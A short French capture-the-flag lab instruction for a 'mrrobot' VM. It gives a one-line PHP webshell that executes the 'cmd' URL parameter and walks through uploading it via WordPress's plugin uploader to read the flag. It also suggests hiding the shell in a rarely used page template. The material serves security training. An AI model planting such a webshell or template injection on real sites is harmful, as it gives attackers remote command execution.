Créer un webshell php basique qui execute la commande shell passée dans le paramètre ?cmd=xxxxx
Lui donner comme nom : webshell_VOTRENOM.php
````
<?php system($_GET['cmd']); ?>
````

Aller sur l'onglet Plugins, [Add new],[Upload plugin], [brows], [Install now]   
Aller sur l'onglet Media, trouvez votre shell... Cliquez dessus et trouvez son url:
Lancez la commande id
````
http://mrrobot/wp-content/uploads/date/webshell_VOTRENOM.php?cmd=id
````

Le flag est l'id sous lequel tourne le serveur.

Note: Si cette solution ne marche pas, il est possible de modifier les templates des pages pour injecter votre shell.
Dans ce cas, prenez un webshell non-bloquant, et modifiez un template rarement utilisé. Evitez header et footer...
Note: N'oubliez pas de revenir effacer ce shell quand vous aurez terminé la VM.
